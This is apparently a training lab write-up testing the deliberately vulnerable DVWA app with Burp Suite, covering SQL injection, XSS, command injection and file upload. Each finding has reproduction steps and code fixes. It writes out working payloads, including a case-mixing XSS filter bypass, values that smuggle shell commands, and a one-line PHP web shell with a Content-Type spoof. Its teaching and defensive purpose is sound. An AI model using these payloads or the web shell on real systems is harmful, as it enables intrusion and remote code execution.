# Task 3: Web Application Testing with Burp Suite (DVWA)

Tested **DVWA (Damn Vulnerable Web Application)** on an isolated VirtualBox Host-Only lab (`192.168.56.0/24` on `vboxnet0`) using **Burp Suite** (Proxy & Repeater) across **Low** and **Medium** security levels.

## Lab Environment
- **Attacker Machine:** Kali Linux (`192.168.56.102`) with Burp Suite & Firefox (`127.0.0.1:8080`)
- **Target Machine:** Metasploitable 2 (`192.168.56.101`) hosting DVWA (`http://192.168.56.101/dvwa/`)
- **Tools Used:** Burp Suite Community Edition (Proxy, Repeater), Firefox

## Setup Steps
1. Started Burp Suite on `127.0.0.1:8080` with a temporary project and default settings.
2. Configured Firefox manual proxy to `127.0.0.1:8080` (with the "No proxy for" field cleared so local `192.168.56.101` traffic is captured).
3. Logged into DVWA (`admin` / `password`) and verified `200`/`302` HTTP traffic inside Burp **Proxy → HTTP history**.

## Findings, Steps to Reproduce & Code-Level Fixes

### 1. SQL Injection (SQLi)
- **Severity:** Critical
- **Steps to Reproduce:**
  - *Low:* Enter `' OR '1'='1` in the User ID field and click Submit. Inspect the dumped database rows in Burp Repeater.
  - *Medium:* Submit the dropdown normally, send the `POST` request to Burp Repeater, and modify `id=1` in the request body to `id=1 OR 1=1`.
- **Root Cause:** User input is concatenated directly into SQL queries without parameterization.
- **Code Fix (Parameterized Queries / Prepared Statements):**
    $stmt = $pdo->prepare("SELECT first_name, last_name FROM users WHERE user_id = :id");
    $stmt->execute(['id' => $id]);

### 2. Cross-Site Scripting (XSS) — Reflected & Stored
- **Severity:** High
- **Steps to Reproduce:**
  - *Reflected (Low):* Submit `<script>alert('XSS-Reflected')</script>` in the name field.
  - *Reflected (Medium):* Bypass lowercase `<script>` filtering using mixed case: `<ScRiPt>alert('XSS-Reflected')</ScRiPt>`.
  - *Stored (Low):* Submit `<script>alert('XSS-Stored')</script>` in the guestbook Message field.
  - *Stored (Medium):* Intercept the guestbook POST request in Burp Proxy and change `txtName` to `<ScRiPt>alert('XSS-Stored')</ScRiPt>`.
- **Root Cause:** Untrusted user input is reflected or stored and rendered directly into HTML without output encoding.
- **Code Fix (Context-Aware Output Encoding):**
    echo '<pre>Hello ' . htmlspecialchars($name, ENT_QUOTES, 'UTF-8') . '</pre>';

### 3. Command Injection
- **Severity:** Critical
- **Steps to Reproduce:**
  - *Low:* Submit `127.0.0.1; id` in the ping utility and observe `uid=33(www-data)`.
  - *Medium:* Bypass `;` and `&&` filtering with a single pipe: `127.0.0.1 | id`.
- **Root Cause:** Unsanitized input is passed directly to OS shell execution (`shell_exec`).
- **Code Fix (Strict Allowlist Validation & Argument Escaping):**
    if (filter_var($target, FILTER_VALIDATE_IP)) {
        $cmd = shell_exec('ping -c 4 ' . escapeshellarg($target));
    }

### 4. Insecure File Upload
- **Severity:** Critical
- **Steps to Reproduce:**
  - *Low:* Create `shell.php` (`<?php system($_GET["cmd"]); ?>`), upload directly, and visit `/dvwa/hackable/uploads/shell.php?cmd=whoami`.
  - *Medium:* Intercept the upload request in Burp Proxy, change `Content-Type: application/x-php` to `Content-Type: image/jpeg`, forward, and visit `/dvwa/hackable/uploads/shell.php?cmd=id`.
- **Root Cause:** Relies on client-supplied `Content-Type` headers and allows executable `.php` extensions inside a web-accessible directory.
- **Code Fix:**
  - Allowlist only required non-executable extensions (e.g., `.jpg`, `.png`).
  - Inspect file magic bytes / MIME type server-side using `finfo_file()`.
  - Rename uploaded files to random UUIDs and store them outside the web root with script execution disabled.

## Screenshots
- [01 - Burp Suite Proxy Capturing DVWA Traffic](screenshots/01-burp-proxy-dvwa.png)
- [02 - SQL Injection (Low & Medium in Repeater)](screenshots/02-sql-injection.png)
- [03 - Reflected & Stored XSS](screenshots/03-xss-reflected-stored.png)
- [04 - Command Injection (Low & Medium)](screenshots/04-command-injection.png)
- [05 - Insecure File Upload & RCE](screenshots/05-file-upload.png)
